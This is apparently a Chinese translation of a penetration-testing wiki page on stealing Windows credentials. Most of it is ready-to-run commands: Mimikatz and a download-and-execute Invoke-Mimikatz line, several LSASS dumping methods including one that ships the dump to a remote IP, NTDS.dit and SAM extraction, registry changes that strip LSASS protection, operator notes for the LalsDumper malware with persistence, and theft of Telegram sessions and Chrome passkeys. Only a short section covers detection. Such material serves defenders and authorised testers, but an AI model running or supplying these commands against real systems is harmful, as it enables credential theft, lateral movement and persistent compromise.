# <span class="translation-source-anchor" id="stealing-windows-credentials"></span>窃取 Windows 凭据

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="credentials-mimikatz"></span>Mimikatz 凭据

```bash
#Elevate Privileges to extract the credentials
privilege::debug #This should give am error if you are Admin, butif it does, check if the SeDebugPrivilege was removed from Admins
token::elevate
#Extract from lsass (memory)
sekurlsa::logonpasswords
#Extract from lsass (service)
lsadump::lsa /inject
#Extract from SAM
lsadump::sam
#One liner
mimikatz "privilege::debug" "token::elevate" "sekurlsa::logonpasswords" "lsadump::lsa /inject" "lsadump::sam" "lsadump::cache" "sekurlsa::ekeys" "exit"
```

**了解 Mimikatz 的其他功能，请查看** [**此页面**](credentials-mimikatz.md)。

### <span class="translation-source-anchor" id="invoke-mimikatz"></span>调用 Mimikatz

```bash
IEX (New-Object System.Net.Webclient).DownloadString('https://raw.githubusercontent.com/clymb3r/PowerShell/master/Invoke-Mimikatz/Invoke-Mimikatz.ps1')
Invoke-Mimikatz -DumpCreds #Dump creds from memory
Invoke-Mimikatz -Command '"privilege::debug" "token::elevate" "sekurlsa::logonpasswords" "lsadump::lsa /inject" "lsadump::sam" "lsadump::cache" "sekurlsa::ekeys" "exit"'
```

[**在此了解一些可能的凭据保护措施。**](credentials-protections.md) **这些保护措施可以防止 Mimikatz 提取部分凭据。**

## <span class="translation-source-anchor" id="credentials-with-meterpreter"></span>使用 Meterpreter 获取凭据

使用我创建**的** [**凭据插件**](https://github.com/carlospolop/MSF-Credentials)，在受害者机器上**搜索密码和哈希值**。

```bash
#Credentials from SAM
post/windows/gather/smart_hashdump
hashdump

#Using kiwi module
load kiwi
creds_all
kiwi_cmd "privilege::debug" "token::elevate" "sekurlsa::logonpasswords" "lsadump::lsa /inject" "lsadump::sam"

#Using Mimikatz module
load mimikatz
mimikatz_command -f "sekurlsa::logonpasswords"
mimikatz_command -f "lsadump::lsa /inject"
mimikatz_command -f "lsadump::sam"
```

## <span class="translation-source-anchor" id="bypassing-av"></span>绕过 AV

### Procdump + Mimikatz

由于[**SysInternals** ](https://docs.microsoft.com/en-us/sysinternals/downloads/sysinternals-suite)的**Procdump** **是 Microsoft 的合法工具**，因此 Defender 不会检测到它。\
你可以使用此工具**转储 lsass 进程**，**下载转储文件**，然后从转储文件中**提取** **本地凭据**。

你也可以使用 [SharpDump](https://github.com/GhostPack/SharpDump)。

```bash:Dump lsass
#Local
C:\procdump.exe -accepteula -ma lsass.exe lsass.dmp
#Remote, mount https://live.sysinternals.com which contains procdump.exe
net use Z: https://live.sysinternals.com
Z:\procdump.exe -accepteula -ma lsass.exe lsass.dmp
# Get it from webdav
\\live.sysinternals.com\tools\procdump.exe -accepteula -ma lsass.exe lsass.dmp
```

```c:Extract credentials from the dump
//Load the dump
mimikatz # sekurlsa::minidump lsass.dmp
//Extract credentials
mimikatz # sekurlsa::logonPasswords
```

使用 [SprayKatz](https://github.com/aas-n/spraykatz) 可自动完成此过程：`./spraykatz.py -u H4x0r -p L0c4L4dm1n -t 192.168.1.0/24`

**注意**：某些 **AV** 可能会将 **使用 procdump.exe 转储 lsass.exe** **检测**为 **恶意**， 这是因为它们会**检测**字符串 **“procdump.exe”和“lsass.exe”**。因此，更**隐蔽**的做法是将 lsass.exe 的 **PID** 作为**参数** **传递**给 procdump， 而**不是**传入**名称 lsass.exe。**

### <span class="translation-source-anchor" id="dumping-lsass-with-comsvcsdll"></span>使用 **comsvcs.dll** 转储 lsass

位于 `C:\Windows\System32` 中的 **comsvcs.dll** 是一个 DLL，负责在进程崩溃时**转储进程内存**。此 DLL 包含一个名为 **`MiniDumpW`** 的**函数**，可通过 `rundll32.exe` 调用。\
前两个参数无关紧要，但第三个参数分为三个部分。要转储的进程 ID 是第一部分，转储文件的位置是第二部分，第三部分必须是单词 **full**。没有其他可选项。\
解析这三个部分后，DLL 会创建转储文件，并将指定进程的内存写入该文件。\
可以使用 **comsvcs.dll** 转储 lsass 进程，因此无需上传并运行 procdump。此方法的详细说明见 [https://en.hackndo.com/remote-lsass-dump-passwords/](https://en.hackndo.com/remote-lsass-dump-passwords)。<sup>[[9]](#references)</sup>

执行时使用以下命令：

```bash
rundll32.exe C:\Windows\System32\comsvcs.dll MiniDump <lsass pid> lsass.dmp full
```

**你可以通过** [**lssasy**](https://github.com/Hackndo/lsassy)。

**基于序号的调用：** `rundll32.exe` 可以使用 `#+000024` 调用同一个 `comsvcs.dll` 导出函数，而不必指定 `MiniDump`。在报告的案例中，`tasklist` 和 `find` 确定了 LSASS 的 PID。这会改变命令行，但不会改变转储 LSASS 所需的访问权限。输出文件不必使用 `.dmp` 扩展名。<sup>[[19]](#references)</sup>

```cmd
rundll32.exe C:\Windows\System32\comsvcs.dll,#+000024 <lsass_pid> C:\Windows\Temp\lsass.dmp full
```

### <span class="translation-source-anchor" id="dumping-lsass-with-task-manager"></span>**使用任务管理器转储 lsass**

1. 右键单击任务栏，然后单击“任务管理器”
2. 单击“详细信息”
3. 在“进程”选项卡中搜索“本地安全机构进程”
4. 右键单击“本地安全机构进程”，然后单击“创建转储文件”。

### <span class="translation-source-anchor" id="dumping-lsass-with-procdump"></span>使用 procdump 转储 lsass

[Procdump](https://docs.microsoft.com/en-us/sysinternals/downloads/procdump) 是微软签名的二进制文件，属于 [sysinternals](https://docs.microsoft.com/en-us/sysinternals/) 套件。

现有的完整系统崩溃转储，或存放在可访问用户文件夹中的压缩副本，可能会保留凭据材料，供离线分析。诸如 `MEMORY.DMP` 和 `MEMORY.7z` 这样的文件名只能作为排查线索：请核实其来源和访问权限，不要假定其中包含可用或当前有效的凭据。

```
Get-Process -Name LSASS
.\procdump.exe -ma 608 lsass.dmp
```

## <span class="translation-source-anchor" id="offline-credential-extraction-from-vm-snapshots"></span>从虚拟机快照中离线提取凭据

可读取的虚拟机备份可能包含已保存的**来宾内存映像**，即使无法访问正在运行的来宾系统或 LSASS 也是如此。对于 VMware，请识别 `.vmsn` 快照元数据及其配套的 `.vmem` 文件（如果存在）；不要将二者与 `.vmdk` 磁盘映像混淆。`VMkatz` 可解析快照或虚拟机目录输入，并从来宾内存中恢复诸如哈希和票据等 [Windows 登录会话凭据](credentials-mimikatz.md)。它还可以检查虚拟磁盘中的 SAM/LSA 材料。前提是能够访问备份文件，而不是拥有实时虚拟机的调试权限。<sup>[[17]](#references)[[18]](#references)</sup>

```bash
vmkatz snapshot.vmsn
vmkatz --disk disk.vmdk snapshot.vmsn   # Resolve paged-out data when a disk is available
vmkatz /path/to/vm-directory/          # Discover supported VM files
```

在 Checkpoint 的示例中，从独立虚拟机快照中恢复了一个**本地**管理员 NT 哈希。只有在另行确认密码重复使用后，才成功通过域身份验证；备份中的本地哈希本身并不等同于域凭据。在内存受限的主机上，VMkatz 可能会逐步扫描并释放内存页，但将快照复制到内存更大的分析主机上仍可能更合适。<sup>[[17]](#references)[[18]](#references)</sup>

## <span class="translation-source-anchor" id="dumpin-lsass-with-pplblade"></span>使用 PPLBlade 转储 lsass

[**PPLBlade**](https://github.com/tastypepperoni/PPLBlade) 是一款受保护进程转储工具，支持对内存转储进行混淆，并将其传输到远程工作站，而无需将其写入磁盘。

**主要功能**：

1. 绕过 PPL 保护
2. 混淆内存转储文件，以规避 Defender 基于特征码的检测机制
3. 使用 RAW 和 SMB 上传方式上传内存转储，而不将其写入磁盘（无文件转储）

```bash
PPLBlade.exe --mode dump --name lsass.exe --handle procexp --obfuscate --dumpmode network --network raw --ip 192.168.1.17 --port 1234
```

## <span class="translation-source-anchor" id="lalsdumper--ssp-based-lsass-dumping-without-minidumpwritedump"></span>LalsDumper——基于 SSP 的 LSASS 转储工具，不使用 MiniDumpWriteDump

Ink Dragon 部署了一款名为 **LalsDumper** 的三阶段转储工具，它从不调用 `MiniDumpWriteDump`，因此针对该 API 的 EDR 钩子不会触发：<sup>[[3]](#references)</sup>

1. **第一阶段加载器（`lals.exe`）**——在 `fdp.dll` 中搜索由 32 个小写 `d` 字符组成的占位符，将其替换为 `rtu.txt` 的绝对路径，把修改后的 DLL 保存为 `nfdp.dll`，并调用 `AddSecurityPackageA("nfdp","fdp")`。这会强制 **LSASS** 将恶意 DLL 作为新的安全支持提供程序（SSP）加载。
2. **LSASS 内部的第二阶段**——LSASS 加载 `nfdp.dll` 时，该 DLL 会读取 `rtu.txt`，将每个字节与 `0x20` 进行异或运算，然后将解码后的数据块映射到内存中，再转移执行权。
3. **第三阶段转储器**——映射到内存中的载荷使用从哈希化 API 名称解析出的**直接系统调用**重新实现 MiniDump 逻辑（`seed = 0xCD7815D6; h ^= (ch + ror32(h,8))`）。名为 `Tom` 的专用导出函数会打开 `%TEMP%\<pid>.ddt`，将压缩后的 LSASS 转储流式写入文件，然后关闭句柄，以便稍后进行数据外传。

操作员须知：

* 将 `lals.exe`、`fdp.dll`、`nfdp.dll` 和 `rtu.txt` 放在同一目录中。第一阶段会将硬编码的占位符替换为 `rtu.txt` 的绝对路径，因此将它们分开放置会破坏整个流程。
* 注册时会将 `nfdp` 追加到 `HKLM\SYSTEM\CurrentControlSet\Control\Lsa\Security Packages`。你也可以自行设置该值，让 LSASS 在每次启动时重新加载 SSP。
* `%TEMP%\*.ddt` 文件是压缩转储。先在本地解压，然后将其交给 Mimikatz/Volatility 提取凭据。
* 运行 `lals.exe` 需要管理员权限和 SeTcb 权限，才能成功调用 `AddSecurityPackageA`；调用返回后，LSASS 会自动加载恶意 SSP 并执行第二阶段。
* 从磁盘删除 DLL 并不会将其从 LSASS 中卸载。可以删除注册表项并重启 LSASS（重启系统），也可以保留它以实现长期持久化。

## CrackMapExec

### <span class="translation-source-anchor" id="dump-sam-hashes"></span>转储 SAM 哈希

```
cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --sam
```

### <span class="translation-source-anchor" id="dump-lsa-secrets"></span>转储 LSA 机密

```
cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --lsa
```

### <span class="translation-source-anchor" id="dump-the-ntdsdit-from-target-dc"></span>从目标域控制器转储 NTDS.dit

```
cme smb 192.168.1.100 -u UserNAme -p 'PASSWORDHERE' --ntds
#~ cme smb 192.168.1.100 -u UserNAme -p 'PASSWORDHERE' --ntds vss
```

### <span class="translation-source-anchor" id="dump-the-ntdsdit-password-history-from-target-dc"></span>从目标域控制器转储 NTDS.dit 密码历史记录

```
#~ cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --ntds-history
```

### <span class="translation-source-anchor" id="show-the-pwdlastset-attribute-for-each-ntdsdit-account"></span>显示每个 NTDS.dit 帐户的 pwdLastSet 属性

```
#~ cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --ntds-pwdLastSet
```

## <span class="translation-source-anchor" id="stealing-sam--system"></span>窃取 SAM 和 SYSTEM

这些文件应**位于** _C:\windows\system32\config\SAM_ 和 _C:\windows\system32\config\SYSTEM。_ 但**不能直接以常规方式复制它们**，因为它们受到保护。

### <span class="translation-source-anchor" id="from-registry"></span>从注册表获取

窃取这些文件最简单的方法是从注册表中获取副本：

```
reg save HKLM\sam sam
reg save HKLM\system system
reg save HKLM\security security
```

**下载**这些文件到你的 Kali 机器上，并使用以下方法**提取哈希**：

```
samdump2 SYSTEM SAM
impacket-secretsdump -sam sam -security security -system system LOCAL
```

### <span class="translation-source-anchor" id="volume-shadow-copy"></span>卷影复制

你可以使用此服务复制受保护的文件。你需要拥有管理员权限。

如需了解如何使用可读取网络共享中已公开的快照，请参阅[SMB 以前的版本](../../network-services-pentesting/pentesting-smb/#read-previous-versions-exposed-by-a-share)。

#### <span class="translation-source-anchor" id="using-vssadmin"></span>使用 vssadmin

vssadmin 二进制文件仅在 Windows Server 版本中提供

```bash
vssadmin create shadow /for=C:
#Copy SAM
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy8\windows\system32\config\SAM C:\Extracted\SAM
#Copy SYSTEM
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy8\windows\system32\config\SYSTEM C:\Extracted\SYSTEM
#Copy ntds.dit
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy8\windows\ntds\ntds.dit C:\Extracted\ntds.dit

# You can also create a symlink to the shadow copy and access it
mklink /d c:\shadowcopy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\
```

但你也可以通过 **Powershell** 执行相同操作。以下示例演示了**如何复制 SAM 文件**（使用的硬盘是“C:”，文件保存到 C:\users\Public），不过你可以用这种方法复制任何受保护的文件：

```bash
$service=(Get-Service -name VSS)
if($service.Status -ne "Running"){$notrunning=1;$service.Start()}
$id=(gwmi -list win32_shadowcopy).Create("C:\","ClientAccessible").ShadowID
$volume=(gwmi win32_shadowcopy -filter "ID='$id'")
cmd /c copy "$($volume.DeviceObject)\windows\system32\config\sam" C:\Users\Public
cmd /c copy "$($volume.DeviceObject)\windows\system32\config\system" C:\Users\Public
cmd /c copy "$($volume.DeviceObject)\windows\ntds\ntds.dit" C:\Users\Public
$volume.Delete();if($notrunning -eq 1){$service.Stop()}
```

书中代码：[https://0xword.com/es/libros/99-hacking-windows-ataques-a-sistemas-y-redes-microsoft.html](https://0xword.com/es/libros/99-hacking-windows-ataques-a-sistemas-y-redes-microsoft.html)<sup>[[7]](#references)</sup>

### Invoke-NinjaCopy

最后，你也可以使用 [**PS 脚本 Invoke-NinjaCopy**](https://github.com/PowerShellMafia/PowerSploit/blob/master/Exfiltration/Invoke-NinjaCopy.ps1)复制 SAM、SYSTEM 和 ntds.dit。

```bash
Invoke-NinjaCopy.ps1 -Path "C:\Windows\System32\config\sam" -LocalDestination "c:\copy_of_local_sam"
```

## <span class="translation-source-anchor" id="active-directory-credentials---ntdsdit"></span>**Active Directory 凭据 - NTDS.dit**

**NTDS.dit** 文件被称为 **Active Directory** 的核心，其中保存着有关用户对象、组及其成员关系的重要数据。域用户的**密码哈希**就存储在此文件中。该文件是一个 **可扩展存储引擎 (ESE)** 数据库，位于 **_%SystemRoom%/NTDS/ntds.dit_**。

此数据库中维护着三个主要表：

- **数据表**：该表用于存储用户和组等对象的详细信息。
- **链接表**：用于跟踪关系，例如组成员关系。
- **SD 表**：此处存储每个对象的**安全描述符**，以确保对所存储对象进行安全保护和访问控制。

Christoffer Andersson 对数据库层的研究更详细地记录了这些表及其特定于版本的行为。<sup>[[8]](#references)</sup>

Windows 使用 _Ntdsa.dll_ 与该文件交互，而该文件由 _lsass.exe_ 使用。随后，**部分** **NTDS.dit** 文件可能位于 **`lsass` 内存中**（由于使用了**缓存**来提升性能，因此可能可以在其中找到最近访问的数据）。

#### <span class="translation-source-anchor" id="decrypting-the-hashes-inside-ntdsdit"></span>解密 NTDS.dit 中的哈希

该哈希经过三重加密：

1. 使用 **BOOTKEY** 和 **RC4** 解密密码加密密钥（**PEK**）。
2. 使用 **PEK** 和 **RC4** 解密 **哈希**。
3. 使用 **DES** 解密 **哈希**。

**PEK** 在每个域控制器上都具有**相同的值**，但它在 **NTDS.dit** 中经过**加密**，使用该域控制器专属的 来自该域控制器 **SYSTEM** 配置单元的 **BOOTKEY** 加密。因此，提取凭据需要同时具备 **NTDS.dit** 和 **SYSTEM**（`C:\Windows\System32\config\SYSTEM`）。

另一种[内核句柄表重定向技术](../../binary-exploitation/windows-kernel-exploitation/file-handle-table-object-redirection.md)可以在不使用 VSS 的情况下复制已打开的 NTDS 文件对象，但需要在域控制器上具备任意内核读写原语。<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="copying-ntdsdit-using-ntdsutil"></span>使用 Ntdsutil 复制 NTDS.dit

自 Windows Server 2008 起可用。

```bash
ntdsutil "ac i ntds" "ifm" "create full c:\copy-ntds" quit quit
```

你也可以使用[**卷影复制**](#stealing-sam-and-system)技巧来复制 **ntds.dit** 文件。请记住，你还需要一份 **SYSTEM 文件**（同样，可以[**从注册表转储该文件，或使用卷影复制**](#stealing-sam-and-system)技巧）。

### <span class="translation-source-anchor" id="extracting-hashes-from-ntdsdit"></span>**从 NTDS.dit 提取哈希**

一旦你**获取**了 **NTDS.dit** 和 **SYSTEM** 文件，就可以使用 _secretsdump.py_ 等工具来**提取哈希**：

```bash
secretsdump.py LOCAL -ntds ntds.dit -system SYSTEM -outputfile credentials.txt
```

你也可以使用有效的域管理员用户**自动提取哈希**：

```
secretsdump.py -just-dc-ntlm <DOMAIN>/<USER>@<DOMAIN_CONTROLLER>
```

对于**较大的 NTDS.dit 文件**，建议使用 [gosecretsdump](https://github.com/c-sto/gosecretsdump) 进行提取。

最后，你也可以使用 **metasploit 模块**：_post/windows/gather/credentials/domain_hashdump_，或使用 **mimikatz** `lsadump::lsa /inject`

### <span class="translation-source-anchor" id="extracting-domain-objects-from-ntdsdit-to-an-sqlite-database"></span>**将 NTDS.dit 中的域对象提取到 SQLite 数据库**

可以使用 [ntdsdotsqlite](https://github.com/almandin/ntdsdotsqlite) 将 NTDS 对象提取到 SQLite 数据库中。该工具不仅会提取机密，还会提取完整对象及其属性，以便在获取原始 NTDS.dit 文件后进一步提取信息。

```
ntdsdotsqlite ntds.dit -o ntds.sqlite --system SYSTEM.hive
```

`SYSTEM` 配置单元是可选的，但可用于解密机密（NT 和 LM 哈希、补充凭据，例如明文密码、Kerberos 或信任密钥，以及 NT 和 LM 密码历史记录）。除其他信息外，还会提取以下数据：用户和计算机账户及其哈希、UAC 标志、上次登录和密码更改的时间戳、账户描述、名称、UPN、SPN、组及递归成员关系、组织单位树及其成员关系、受信任域及其信任类型、方向和属性……

## Lazagne

从[此处](https://github.com/AlessandroZ/LaZagne/releases)下载二进制文件。你可以使用该文件从多种软件中提取凭据。

```
lazagne.exe all
```

## <span class="translation-source-anchor" id="other-tools-for-extracting-credentials-from-sam-and-lsass"></span>用于从 SAM 和 LSASS 提取凭据的其他工具

### <span class="translation-source-anchor" id="windows-credentials-editor-wce"></span>Windows 凭据编辑器（WCE）

此工具可用于从内存中提取凭据。下载地址：[http://www.ampliasecurity.com/research/windows-credentials-editor/](https://www.ampliasecurity.com/research/windows-credentials-editor/)

### fgdump

从 SAM 文件中提取凭据

```
You can find this binary inside Kali, just do: locate fgdump.exe
fgdump.exe
```

### PwDump

从 SAM 文件中提取凭据

```
You can find this binary inside Kali, just do: locate pwdump.exe
PwDump.exe -o outpwdump -x 127.0.0.1
type outpwdump
```

### PwDump7

从[ http://www.tarasco.org/security/pwdump_7](http://www.tarasco.org/security/pwdump_7)下载，然后只需**运行它**，即可提取密码。

## <span class="translation-source-anchor" id="mining-idle-rdp-sessions-and-weakening-security-controls"></span>挖掘空闲的 RDP 会话并削弱安全控制

Ink Dragon 的 FinalDraft RAT 包含一个 `DumpRDPHistory` 任务器，其技术对任何红队人员都很有用：<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="dumprdphistory-style-telemetry-collection"></span>DumpRDPHistory 风格的遥测数据收集

* **出站 RDP 目标** – 解析 `HKU\<SID>\SOFTWARE\Microsoft\Terminal Server Client\Servers\*` 下的每个用户配置单元。每个子项都存储服务器名称、`UsernameHint` 和最后写入时间戳。你可以用 PowerShell 复现 FinalDraft 的逻辑：

  ```powershell
  Get-ChildItem HKU:\ | Where-Object { $_.Name -match "S-1-5-21" } | ForEach-Object {
      Get-ChildItem "${_.Name}\SOFTWARE\Microsoft\Terminal Server Client\Servers" -ErrorAction SilentlyContinue |
        ForEach-Object {
            $server = Split-Path $_.Name -Leaf
            $user = (Get-ItemProperty $_.Name).UsernameHint
            "OUT:$server:$user:$((Get-Item $_.Name).LastWriteTime)"
        }
  }
  ```

* **入站 RDP 证据** – 查询 `Microsoft-Windows-TerminalServices-LocalSessionManager/Operational` 日志中的事件 ID **21**（成功登录）和 **25**（断开连接），以确定谁管理过这台机器：

  ```powershell
  Get-WinEvent -LogName "Microsoft-Windows-TerminalServices-LocalSessionManager/Operational" \
    | Where-Object { $_.Id -in 21,25 } \
    | Select-Object TimeCreated,@{n='User';e={$_.Properties[1].Value}},@{n='IP';e={$_.Properties[2].Value}}
  ```

确定哪位域管理员经常连接后，在其**已断开连接**的会话仍存在时，使用 LalsDumper/Mimikatz 转储 LSASS。CredSSP + NTLM 回退会将其验证器和令牌留在 LSASS 中，随后便可通过 SMB/WinRM 重放这些信息，以获取 `NTDS.dit` 或在域控制器上建立持久化。

### <span class="translation-source-anchor" id="registry-downgrades-targeted-by-finaldraft"></span>FinalDraft 针对的注册表降级设置

该植入程序还会篡改多个注册表项，以便更轻松地窃取凭据：<sup>[[3]](#references)</sup>

```cmd
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v DisableRestrictedAdmin /t REG_DWORD /d 1 /f
reg add HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v LocalAccountTokenFilterPolicy /t REG_DWORD /d 1 /f
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v DSRMAdminLogonBehavior /t REG_DWORD /d 2 /f
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v RunAsPPL /t REG_DWORD /d 0 /f
```

* `DisableRestrictedAdmin=1` 会为入站 RDP 禁用 Restricted Admin；它**不会**启用通过该模式进行哈希传递。将值设为 `0` 可在目标端启用 Restricted Admin，但客户端必须请求 `/RestrictedAdmin`，或使用要求启用 Restricted Admin 的策略。<sup>[[14]](#references)</sup>仅凭哈希无法获得远程管理员权限；请参阅[RDP 身份验证前提条件](../../network-services-pentesting/pentesting-rdp.md)。<sup>[[15]](#references)</sup>
* `LocalAccountTokenFilterPolicy=1` 会禁用 UAC 令牌筛选，使本地管理员通过网络获得不受限制的令牌。
* `DSRMAdminLogonBehavior=2` 允许 DSRM 管理员在域控制器（DC）在线时登录，从而为攻击者提供另一个内置的高权限账户。
* `RunAsPPL=0` 会移除 LSASS 的 PPL 保护，使 LalsDumper 等转储工具可以轻易访问内存。

## <span class="translation-source-anchor" id="hmailserver-configuration-credentials-post-compromise"></span>hMailServer 配置凭据（入侵后）

根据安装布局，检查准确的配置文件 `C:\Program Files\hMailServer\Bin\hMailServer.ini`、`C:\Program Files (x86)\hMailServer\Bin\hMailServer.ini` 和 `C:\ProgramData\hMailServer\hMailServer.ini`。可读取且非空的 `[Security] AdministratorPassword=` 值是 hMailServer 管理员密码哈希；它并不能证明这是 Windows Administrator 密码。如果该凭据被找回，只有在独立验证确认密码被重复使用且具备登录权限后，才能据此转向 Windows 帐户。

对于使用 SQL CE 数据库的安装，INI 中单独的 `[Database] Password=` 值用于保护数据库。在旧版安装中，此值使用静态密钥 `THIS_KEY_IS_NOT_SECRET` 进行 Blowfish 加密，并交换 4 字节字的字节序。使用 INI 中的十六进制字符串运行此 Python 代码片段：<sup>[[2]](#references)</sup>

首先确认当前帐户可以读取以下**两者**：INI 文件和对应的 SQL CE `.sdf` 数据库。INI 密码用于保护数据库；它与其中存储的邮箱帐户哈希值相互独立。检查或升级正在使用的数据库时，务必操作**副本**，切勿使用线上文件。

```python
from Crypto.Cipher import Blowfish
import binascii

def swap4(data):
    return b"".join(data[i:i+4][::-1] for i in range(0, len(data), 4))
enc_hex = "HEX_FROM_HMAILSERVER_INI"
enc = binascii.unhexlify(enc_hex)
key = b"THIS_KEY_IS_NOT_SECRET"
plain = swap4(Blowfish.new(key, Blowfish.MODE_ECB).decrypt(swap4(enc))).rstrip(b"\x00")
print(plain.decode())
```

获得明文密码后，复制 SQL CE 数据库以避免文件锁定，加载 32 位提供程序，并在需要时先升级，再查询哈希值：

```powershell
Copy-Item "C:\Program Files (x86)\hMailServer\Database\hMailServer.sdf" C:\Windows\Temp\
Add-Type -Path "C:\Program Files (x86)\Microsoft SQL Server Compact Edition\v4.0\Desktop\System.Data.SqlServerCe.dll"
$engine = New-Object System.Data.SqlServerCe.SqlCeEngine("Data Source=C:\Windows\Temp\hMailServer.sdf;Password=[DBPASS]")
$engine.Upgrade("Data Source=C:\Windows\Temp\hMailServerUpgraded.sdf")
$conn = New-Object System.Data.SqlServerCe.SqlCeConnection("Data Source=C:\Windows\Temp\hMailServerUpgraded.sdf;Password=[DBPASS]"); $conn.Open()
$cmd = $conn.CreateCommand(); $cmd.CommandText = "SELECT accountaddress,accountpassword FROM hm_accounts"; $cmd.ExecuteReader()
```

`accountpassword` 列使用 hMailServer 哈希格式（hashcat 模式 `1421`）。只有当破解出的邮箱密码也被本地或域帐户重复使用，且该帐户具有所需的远程登录权限时，才能据此转向 Windows 用户帐户。

## <span class="translation-source-anchor" id="lsa-logon-callback-interception-lsaaplogonuserex2"></span>LSA 登录回调拦截（LsaApLogonUserEx2）

某些工具会通过拦截 LSA 登录回调 `LsaApLogonUserEx2` 来捕获**明文登录密码**。其原理是挂钩或包装身份验证包回调，从而在**登录过程中**（哈希处理之前）捕获凭据，然后写入磁盘或返回给操作者。常见做法是使用辅助程序注入 LSA 或向其注册，然后记录每次成功的交互式或网络登录事件，包括用户名、域和密码。<sup>[[1]](#references)</sup>

操作说明：
- 需要本地管理员或 SYSTEM 权限，才能在身份验证路径中加载辅助程序。
- 只有发生登录时才会捕获到凭据（具体取决于挂钩方式，可能是交互式、RDP、服务或网络登录）。

## <span class="translation-source-anchor" id="ssms-saved-connection-credentials-sqlstudiobin"></span>SSMS 保存的连接凭据（sqlstudio.bin）

SQL Server Management Studio（SSMS）会将已保存的连接信息存储在每个用户各自的 `sqlstudio.bin` 文件中。专用转储工具可以解析该文件并找回已保存的 SQL 凭据。在只能返回命令输出的 shell 中，通常会将文件编码为 Base64 并打印到标准输出，以此将其导出。<sup>[[1]](#references)</sup>

```cmd
certutil -encode sqlstudio.bin sqlstudio.b64
type sqlstudio.b64
```

在操作者一侧，重建文件并在本地运行转储工具以找回凭据：

```bash
base64 -d sqlstudio.b64 > sqlstudio.bin
```

## <span class="translation-source-anchor" id="browser-session-and-cookie-theft-via-chrome-devtools-protocol"></span>通过 Chrome DevTools 协议窃取浏览器会话和 Cookie

{{#ref}}
../../linux-hardening/software-information/electron-cef-chromium-debugger-abuse.md#enabling-cdp-inside-a-live-chromium-process
{{#endref}}

## <span class="translation-source-anchor" id="telegram-desktop-tdata-session-theft"></span>窃取 Telegram Desktop `tdata` 会话

Telegram Desktop 会将授权信息和帐户状态保存在其 **`tdata`** 目录中。只要授权仍然有效，就可以使用兼容工具加载复制的会话，无需帐户密码即可进行身份验证；如果启用了本地数据加密，窃取者还需要相应的密码。经过身份验证的会话随后可以暴露身份信息、对话和成员关系元数据、消息以及可下载的媒体文件。<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="discovery-and-acquisition"></span>发现与获取

搜索已安装和便携式布局；Microsoft Store 软件包名称各不相同，因此枚举包含 `TelegramMessenge` 的软件包目录，并检查其 `LocalCache\Roaming` 子树。<sup>[[10]](#references)</sup>

```powershell
# Standard Telegram Desktop installation
$env:APPDATA + '\Telegram Desktop\tdata'

# Microsoft Store packages
Get-ChildItem "$env:LOCALAPPDATA\Packages" -Directory |
  Where-Object Name -Like '*TelegramMessenge*' |
  ForEach-Object { Get-ChildItem "$($_.FullName)\LocalCache\Roaming" -Recurse -Directory -Filter tdata -ErrorAction SilentlyContinue }

# Portable/nonstandard copies (expensive and noisy)
Get-ChildItem C:\ -Recurse -Directory -Filter tdata -ErrorAction SilentlyContinue
```

如果常规读取失败，且进程令牌**已经包含并启用** `SeBackupPrivilege`，支持备份的访问方式可作为后备方案；它不会获取该权限，也不会提升进程权限。使用 `CreateFileW` 和 `FILE_FLAG_BACKUP_SEMANTICS` 可以请求备份/还原语义，并在具备所需令牌权限时绕过文件安全检查，但单靠此标志无法突破不兼容的共享锁。<sup>[[10]](#references)[[11]](#references)</sup>

对于被实时锁定的文件，创建/读取一个**卷影副本**；对于被 ACL 阻止的文件，`robocopy /B` 会使用备份模式并绕过文件和目录 ACL。<sup>[[10]](#references)[[12]](#references)</sup>

```cmd
whoami /priv
robocopy "%APPDATA%\Telegram Desktop\tdata" "C:\Temp\tdata" /E /B
```

注重带宽的植入程序可以先仅提交文件路径清单，获取快照标识以及 C2 已存储的路径，然后只上传缺失的文件。因此，在递归枚举 `tdata` 后进行的小规模增量传输，仍可能意味着会话窃取已经成功。<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="detection-and-containment"></span>检测与遏制

关联分析非 Telegram 进程对 `tdata` 的递归访问，以及 `SeBackupPrivilege` 启用、使用备份语义打开文件、VSS 活动，或子进程 `robocopy.exe` 使用 `/B` 的情况。还应搜寻对 `%APPDATA%` 和 `%LOCALAPPDATA%\Packages` 的快速枚举，以及随后同一进程发起的出站连接。遭到入侵后，使用**设置 → 设备**（或**隐私与安全 → 活跃会话**）终止不认识的会话；仅启用两步验证不会撤销已经被盗用的授权。<sup>[[10]](#references)[[13]](#references)</sup>

## <span class="translation-source-anchor" id="passkeys--webauthn-credential-theft-from-chrome-on-windows"></span>从 Windows 上的 Chrome 窃取通行密钥 / WebAuthn 凭据

如果在使用 **Chrome + Google 密码管理器同步通行密钥** 的 Windows 主机上，以**受害者用户**身份获得代码执行权限，那么通行密钥就会成为值得关注的后利用目标，即使**没有管理员/SYSTEM 权限**也一样。<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="interesting-local-artifacts"></span>值得关注的本地工件

```text
%LocalAppData%\Google\Chrome\User Data\<Profile>\Sync Data\LevelDB
%LocalAppData%\Google\Chrome\User Data\<Profile>\passkey_enclave_state
```

- **`Sync Data\LevelDB`** 存储以 protobuf 编码的 **`WebauthnCredentialSpecifics`** 记录。同一用户权限下的进程可以枚举同步通行密钥的 **RP ID**、**用户名**、**凭据 ID** 和加密私钥材料。<sup>[[5]](#references)</sup>
- **`passkey_enclave_state`** 存储本地设备注册状态，例如 **`wrapped_identity_private_key`**，以及用于恢复同步凭据的封装密钥。<sup>[[4]](#references)</sup>

